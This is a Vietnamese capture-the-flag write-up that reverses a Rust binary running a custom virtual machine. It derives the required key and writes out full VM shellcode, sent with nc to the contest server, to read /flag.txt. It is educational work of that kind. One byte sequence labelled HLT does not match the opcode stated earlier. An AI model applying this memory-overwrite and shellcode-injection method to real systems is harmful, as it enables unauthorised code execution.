# Write-up: Obfuscated Nightmare (Reverse Engineering)

## 1. Initial Analysis
Kiểm tra file binary bằng `file` và `checksec`:
```text
nightmare: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked...
RELRO: Full RELRO | Stack: No canary found | NX: NX enabled | PIE: PIE enabled
```
Mở file bằng IDA Pro, đập vào mắt là một lượng code khổng lồ với các hàm xử lý Panic, Unwind, Format,... Đặc trưng không lẫn vào đâu được của một binary được compile bằng **Rust**.
Do file đã bị stripped, việc tìm hàm `main` thực sự đòi hỏi một chút thời gian lướt qua các chuỗi (strings). Lần theo luồng thực thi, mình xác định được hàm main thực sự nằm ở `sub_1B8E0`.

## 2. Dịch ngược kiến trúc Virtual Machine (VM)
Bỏ qua mớ code boilerplate của Rust, logic chính của bài toán nằm trọn trong một cụm hàm được thiết kế dưới dạng **Custom Virtual Machine**.

Tại `sub_1B8E0`, chương trình load một mảng dữ liệu dài `408 bytes` (`0x198`) vào bộ nhớ và gọi `sub_1C360` để thực thi:
```c
  sub_1C1B0((__int64)v1, (__int64)"", 0x198uLL); // Load 408 bytes bytecode
  sub_1C360(v1); // Start VM
```
*(Ghi chú: IDA parse nhầm mảng bytecode này thành chuỗi rỗng `""` do byte đầu tiên của mảng là `0x00`)*.

Tiến hành reverse hàm VM Dispatcher (`sub_1C050` và các hàm con của nó), mình thu được kiến trúc của máy ảo này như sau:
*   **Registers (Thanh ghi):** Có 8 thanh ghi 8-bit (từ `r0` đến `r7`). Trong đó `r4` đóng vai trò là Stack Pointer (SP), `r6` là Instruction Pointer (IP), và `r7` là Zero Flag (ZF).
*   **Instruction Format (Định dạng lệnh):** Mỗi lệnh dài 3 bytes: `[Toán_hạng_1, Opcode, Toán_hạng_2]`.
*   **Instruction Set (Tập lệnh):** Mình đã map lại được các opcode cụ thể dựa vào câu lệnh `switch-case`:
    *   **Nhóm 0x10 (Toán học):** `0x11` (SUB), `0x12` (ADD), `0x13` (XOR). Các lệnh này đều update `r7` (ZF = 1 nếu kết quả = 0).
    *   **Nhóm 0x20 (Di chuyển dữ liệu):** `0x21` (MOV imm), `0x22` (MOV reg), `0x23` (LDR), `0x24` (STR), `0x25` (POP), `0x26` (JMP).
    *   **Nhóm 0x30 (Điều khiển):** `0x31` (CALL), `0x32` (PUSH), `0x33` (JZ), `0x34` (JNZ), `0x35` (HLT).
    *   **Nhóm 0x40:** Các Syscall (In chuỗi, Đọc input,...).

## 3. Extract Bytecode và viết Disassembler
Để biết VM thực sự làm gì, mình cần lấy 408 bytes bytecode ra. Do IDA nhận diện nhầm thành chuỗi `aError+5`, mình vào Hex View, undefine nó và copy raw hex từ offset `0xB077`.

Từ tập lệnh đã phân tích ở bước 2, mình viết một script Python nhỏ để tự động parse đoạn hex này thành Assembly cho dễ đọc:

```python
import sys

offset = 0xB077
size = 408

try:
    with open("nightmare", "rb") as f:
        f.seek(offset)
        bytecode = f.read(size)
except FileNotFoundError:
    sys.exit(1)

print(f"[*] Extracted {len(bytecode)} bytes from offset {hex(offset)}\n")

for ip in range(0, len(bytecode), 3):
    b0, b1, b2 = bytecode[ip], bytecode[ip+1], bytecode[ip+2]
    
    group = b1 & 0xF0
    op = b1 & 0x0F
    
    ins_str = "UNKNOWN"
    
    if group == 0x10:
        if op == 1: ins_str = f"SUB r{b0}, r{b2}"
        elif op == 2: ins_str = f"ADD r{b0}, r{b2}"
        elif op == 3: ins_str = f"XOR r{b0}, r{b2}"
    elif group == 0x20:
        char_val = f" '{chr(b2)}'" if 32 <= b2 <= 126 else ""
        if op == 1: ins_str = f"MOV r{b0}, {hex(b2)}{char_val}"
        elif op == 2: ins_str = f"MOV r{b0}, r{b2}"
        elif op == 3: ins_str = f"LDR r{b0}, [r{b2}]"
        elif op == 4: ins_str = f"STR [r{b2}], r{b0}"
        elif op == 5: ins_str = f"POP r{b0}"
        elif op == 6: ins_str = f"JMP {hex(b0)}"
    elif group == 0x30:
        if op == 1: ins_str = f"CALL {hex(b0)}"
        elif op == 2: ins_str = f"PUSH r{b0}"
        elif op == 3: ins_str = f"JZ {hex(b0)}"
        elif op == 4: ins_str = f"JNZ {hex(b0)}"
        elif op == 5: ins_str = "HLT"
    elif group == 0x40:
        ins_str = f"SYSCALL {hex(b0)}"
        
    print(f"IP: {ip//3:02x} | {b0:02x} {b1:02x} {b2:02x} | {ins_str}")
```

## 4. Phân tích thuật toán kiểm tra AI Key
Chạy script disassembler, mình thu được luồng thực thi của VM:
1. In ra màn hình dòng chữ `AI Key: `.
2. Đọc vào đúng **16 bytes** input từ người dùng.
3. Liên tục gọi đến một hàm tại IP `0x86` (chứa lệnh `LDR r0, [r0]`) để lấy từng ký tự của input ra kiểm tra. Nếu sai, nhảy đến IP `0x74` in chữ `Wrong!` và thoát.

Thuật toán check 16 bytes được chia thành các phần (do tính toán trên thanh ghi 8-bit nên tất cả phép toán đều modulo 256):
*   **[0..3]:** `(r0 ^ 0x41 == 0)`, `(r0 - 0x50 == 0)`, `(r0 + 0xB7 == 0)`, `(r0 ^ 0x13) - 0x3E == 0` -> 4 char đầu là **`API-`**
*   **[4..5]:** `input[4] ^ input[5] == 0x24`. Chọn `A` (0x41) và `e` (0x65) -> **`Ae`**
*   **[6..8]:** Qua một vòng lặp ADD, bản chất là: `(input[6] + input[7] * input[8]) == 64`. Chọn `input[7]=input[8]='0'` (48). => `48*48 = 2304`. Chọn `input[6]='@'` (64). `(64 + 2304) % 256 == 64` (Thỏa mãn). -> **`@00`**
*   **[9..12]:** Tính tổng 4 ký tự so sánh với 255. Chọn `63 + 64 + 64 + 64 = 255` -> **`?@@@`**
*   **[13..15]:** Tổng 3 ký tự == 255. Chọn `85 + 85 + 85` -> **`UUU`**

Ghép lại ta có AI Key hợp lệ: **`API-Ae@00?@@@UUU`**

## 5. VM Escape / Shellcoding
Khi nhập đúng key, VM in ra chữ `Welcome!` sau đó gọi tiếp lệnh:
`SYSCALL 0x5`

Trace lại trong code C, `Syscall 5` thực hiện việc đọc tối đa 765 bytes từ STDIN và **ghi đè thẳng vào vùng nhớ đang thực thi của máy ảo**. 
=> Rõ ràng đây là lỗ hổng cho phép thực thi mã tùy ý trên VM (VM Pwn). Đề bài có gợi ý: *The flag is in /flag.txt*. Mình cần tự viết một đoạn Shellcode bằng opcode của VM này để đọc file.

Quy trình Shellcode:
1. PUSH đường dẫn `/flag.txt\x00` vào Stack của VM.
2. Gọi `SYSCALL 3` (Open file).
3. Gọi `SYSCALL 1` (Read file).
    *   *Lưu ý:* RAM của VM chỉ có 256 bytes. Stack nằm ở cuối RAM. Ban đầu mình định đọc thẳng data vào Stack nhưng bị tràn RAM (Out of Bounds Panic của Rust). Cách fix là ghi kết quả read vào địa chỉ `0` (đầu RAM).
4. Gọi `SYSCALL 2` (Write to stdout).
5. Gọi `HLT` để thoát êm đẹp.

Chi tiết Shellcode:

```assembly
; PUSH "/flag.txt" vào Stack 
00 21 74 00 24 00 00 21 78 00 24 00 00 21 74 00 24 00 00 21 2e 00 24 00
00 21 67 00 24 00 00 21 61 00 24 00 00 21 6c 00 24 00 00 21 66 00 24 00 00 21 2f 00 24 00

; SYSCALL 3: Mở file (r0=r4, r1=9)
00 26 04 01 21 09 03 41 00

; SYSCALL 1: Đọc file (SỬA LẠI: r0=0, r1=80) -> Lưu vào địa chỉ 0
00 21 00 01 21 50 01 41 00

; SYSCALL 2: In ra màn hình (r0=0, r1=80)
00 21 00 01 21 50 02 41 00

; HLT: Dừng máy ảo an toàn
00 42 00
```

Đoạn bytecode tương ứng (bằng Hex):
```text
00217400240000217800240000217400240000212e002400
00216700240000216100240000216c002400002166002400
00212f002400002604012109034100002100012150014100
002100012150024100004200
```

## 6. Lấy Flag
Sử dụng một câu lệnh Python để pipe toàn bộ payload (bao gồm AI Key và VM Shellcode) lên server của giải:

```bash
(python3 -c 'import sys; sys.stdout.buffer.write(b"API-Ae@00?@@@UUU" + bytes.fromhex("00217400240000217800240000217400240000212e00240000216700240000216100240000216c00240000216600240000212f002400002604012109034100002100012150014100002100012150024100004200"))'; sleep 1) | nc 10.42.77.10 1337
```

**Kết quả:**
```
AI Key: Welcome!
RMCTF{5p34k1n6_1n_c0d3!}
```